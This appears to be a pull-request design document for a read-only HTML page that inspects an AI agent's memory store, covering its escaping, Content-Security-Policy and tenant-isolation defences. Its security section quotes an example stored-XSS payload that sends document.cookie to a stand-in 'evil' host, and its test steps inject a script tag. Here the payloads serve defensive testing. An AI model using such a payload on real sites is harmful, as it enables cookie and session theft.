# Feature R7-C3: read-only memory inspection page

**Issue ID:** R7-C3
**Priority:** P2
**Branch:** `feat/memory-inspect-page`
**Origin:** comparative review against `TencentCloud/TencentDB-Agent-Memory` (see `reviews/tencent_agent_memory_comparison.md`)

## Problem

The recurring operational question for any memory system is **"why did the agent recall that —
or fail to?"** SAGE cannot currently answer it without psql.

`/api/v1/stats` reports counts and storage bytes. It does not show:

- what the profile doc currently says (the block injected into *every* system prompt)
- which topic tracks exist and how stale they are
- what was recently stored, with what `fact_type`, `source` and `confidence`
- **the supersede chain** — which is usually the actual answer

That last one matters most. `schema/10_records.sql` never deletes a reconciled fact: it flips
`status` to `superseded` and points `superseded_by` at the replacement, so every automated
merge is reversible. When someone reports "it forgot something it definitely knew", the fact is
usually still there — superseded by a worse LLM rewrite. Finding that today means writing the
join by hand.

Tencent ships MemoryPanel, a React + Tailwind + Vite application, for this. The diagnostic value
is real; the build step is not.

## What this PR changes

| File | Change |
|---|---|
| `src/sage_mcp_server.py` | **New** `GET /api/v1/inspect` — server-rendered HTML, Bearer auth, RLS-scoped |
| `src/sage_mcp_server.py` | **New** pure renderers `_esc`, `_preview`, `_table`, `_render_inspect` |
| `src/sage_mcp_server.py` | **New** constants `INSPECT_RECENT_FACTS`, `INSPECT_SUPERSEDED`, `INSPECT_TEXT_PREVIEW`, `INSPECT_CSP`, `INSPECT_STYLE` |
| `tests/test_inspect_page.py` | **New** — 25 pure tests (incl. 6 escaping cases) + 3 integration |

No new dependency. No JS. No build step. One route and one inline `<style>` block.

### What the page shows

| Section | Source | Why it is there |
|---|---|---|
| Profile doc (L3) | `profiles.profile_doc` | The block injected into every system prompt — the first thing to check when the agent behaves oddly across all sessions |
| Topic tracks (L2) | `topic_tracks` where `status='active'` | Staleness is visible in `updated_at`; a track that stopped updating means the worker stalled |
| Record counts | `facts` grouped by `fact_type, status` | A `superseded` count climbing faster than `active` means reconciliation is eating memory |
| Recent active facts (L1) | newest 50 | What the agent can actually retrieve right now |
| **Supersede chain** | newest 25 `status='superseded'` | The reconciliation audit trail — the "it forgot" answer |
| Consolidation checkpoint | `consolidation_state` | How far behind the worker is, and how close the topic/profile thresholds are |

Every query has a constant `LIMIT`, so page cost does not grow with the corpus.

## Security

**Read this before editing the renderer.**

Every value on this page is untrusted. Facts, topic titles and the profile doc are all model- or
user-authored text — the same content the API labels `MEMORY_CONTEXT_CONTENT_TRUST =
"stored_untrusted"`. A fact whose text is
`<script>fetch('//evil/'+document.cookie)</script>` is a perfectly legal fact, and an attacker
who can get text into memory (which is the *entire point* of a memory system) would otherwise
have stored XSS against the operator's browser.

Three defences, all required, none sufficient alone:

1. **`_esc()` on every interpolated value.** No exceptions — not for enums, not for UUIDs, not
   for timestamps. Those come from the database, and the database is the thing being inspected.
   `_esc` uses `html.escape(quote=True)` so `"` and `'` are escaped too; values land in element
   text today, but escaping quotes means a future edit that moves one into an attribute cannot
   silently open a hole.
2. **`Content-Security-Policy: default-src 'none'`** on the response. Even a miss in (1) cannot
   load, fetch or exfiltrate anything. `style-src 'unsafe-inline'` is present solely for the one
   `<style>` block; there is no `script-src` allowance of any kind and no `unsafe-eval`.
3. **No JavaScript in the page at all**, so there is nothing legitimate for injected script to
   hide among.

Plus `X-Content-Type-Options: nosniff` and `Cache-Control: no-store` — memory content must never
sit in a shared cache or proxy.

`TestEscaping` in `tests/test_inspect_page.py` is the regression net. It asserts the payload is
**escaped, not dropped** — an operator debugging a poisoned memory needs to see what it says.
**If you add a field to the page, add an escaping test for it in the same commit.**

### Authorization

Standard Bearer auth via `authenticate(request)`, then `check_rate_limit`. Every query runs
inside `db_transaction(profile_id)`, so RLS scopes results to the authenticated profile. This
endpoint has **no privileged access** and cannot see another tenant's rows — the same policy
that protects `/memory/search` protects this.

### Getting a browser to it

A browser cannot set an `Authorization` header by typing a URL. Deliberately **not** solved with
a `?key=` query parameter — that puts the API key in browser history, the referrer header and
every access log. Two supported routes instead:

```bash
# 1. Fetch and open locally (works everywhere, zero config)
curl -sS -H "Authorization: Bearer $SAGE_API_KEY" \
    http://127.0.0.1:8744/api/v1/inspect > /tmp/sage.html
xdg-open /tmp/sage.html      # or: start /tmp/sage.html on Windows
```

```nginx
# 2. Have nginx inject the header for an operator-only location.
#    Add to the server block in deploy/setup_nginx_local.sh:
location /api/v1/inspect {
    allow 127.0.0.1;
    deny  all;
    proxy_set_header Authorization "Bearer <operator key>";
    proxy_pass http://127.0.0.1:8744;
}
```

Option 2 keeps the key out of the browser entirely and gates access at the network layer.

## Why not MemoryPanel

Ponytail ladder, rung by rung: the need is "look at rows and their relationships". Server-rendered
HTML does that. A React SPA adds a build step, a bundler, a dependency tree to patch, and a second
deployable — for a page that renders six tables and never mutates anything.

If this ever needs interactivity — filtering, pagination, editing — that is the moment to
reconsider. Not before.

## How to verify (junior dev)

### 1. Pure tests — no database, no server

```powershell
git checkout feat/memory-inspect-page
$env:PYTHONPATH = "src"
python -m pytest tests/test_inspect_page.py -v
```

Expect **25 passed, 3 skipped**. The escaping tests are the ones to read.

### 2. Confirm nothing regressed

```powershell
$env:PYTHONPATH = "src"
python -m pytest tests -q
```

Expect **143 passed, 28 skipped**.

### 3. Look at the page

```bash
curl -sS -H "Authorization: Bearer $SAGE_API_KEY" \
    http://127.0.0.1:8744/api/v1/inspect > /tmp/sage.html
xdg-open /tmp/sage.html
```

### 4. Prove the XSS defence by hand

```bash
# Store a hostile fact
curl -sS -X POST http://127.0.0.1:8744/api/v1/memory/store \
  -H "Authorization: Bearer $SAGE_API_KEY" -H 'Content-Type: application/json' \
  -d "{\"text\": \"<script>alert(1)</script>\", \"embedding\": $(python -c 'print([0.1]*384)')}"

# It must appear escaped, and must NOT appear raw
curl -sS -H "Authorization: Bearer $SAGE_API_KEY" \
  http://127.0.0.1:8744/api/v1/inspect | grep -c '&lt;script&gt;'   # >= 1
curl -sS -H "Authorization: Bearer $SAGE_API_KEY" \
  http://127.0.0.1:8744/api/v1/inspect | grep -c '<script>'         # 0
```

### 5. Verify the response headers

```bash
curl -sS -D- -o/dev/null -H "Authorization: Bearer $SAGE_API_KEY" \
  http://127.0.0.1:8744/api/v1/inspect | grep -Ei 'content-security|nosniff|cache-control'
```

### 6. Verify tenant isolation

```bash
# Profile B's key must never show profile A's facts. RLS enforces this, but
# check it explicitly — this endpoint reads six tables.
curl -sS -H "Authorization: Bearer $KEY_B" \
  http://127.0.0.1:8744/api/v1/inspect | grep -c "$A_ONLY_FACT_TEXT"   # 0
```

## Verification status

Verified against a live PostgreSQL (pgvector/pgvector:pg16, schema via `deploy_schema.sh`):

| Run | Result |
|---|---|
| Pure unit tests, no DB | 25 passed, 3 skipped |
| Full suite, no DB | 143 passed, 28 skipped |
| **Full suite, live DB** | **171 passed, 0 failed, 0 skipped** |

The end-to-end XSS test now genuinely runs: it stores a real `<script>` payload through
`/api/v1/memory/store` and asserts the rendered page contains `&lt;script&gt;` and no raw
`<script>`. The security claim is demonstrated through the full stack, not only at unit level.

**Hard dependency on R7-S1 (PR #57).** `inspect_page` reads `profiles`, which trips the same
incomplete column grant described in `docs/napmem/pr-r7-s1-profile-id-grant.md`. Without #57
this branch shows **2 integration failures**.

## Rollback

Single commit. Additive only — one new route, no schema change, no migration, no change to any
existing endpoint. `git revert` removes the route; nothing else is affected.

## Definition of done

- [ ] `GET /api/v1/inspect` returns HTML for an authenticated profile
- [ ] Unauthenticated request returns 401
- [ ] Response carries CSP `default-src 'none'`, `nosniff` and `no-store`
- [ ] Stored `<script>` renders escaped **and remains visible** as text
- [ ] Attribute-breakout payloads are neutralised
- [ ] Page contains no `<script>`, no `javascript:` and no `on*` handlers
- [ ] A brand-new profile with no data renders without error
- [ ] Every section has a bounded query; page cost is corpus-independent
- [ ] Another profile's key shows none of this profile's rows
- [ ] 25 pure tests pass with no database

## Follow-ups (not in this PR)

- `docs/context-assembly-spec` adds the nginx snippet to `docs/OPERATIONS.md` and the
  "it forgot something" triage path to `docs/napmem/RUNBOOK.md`.
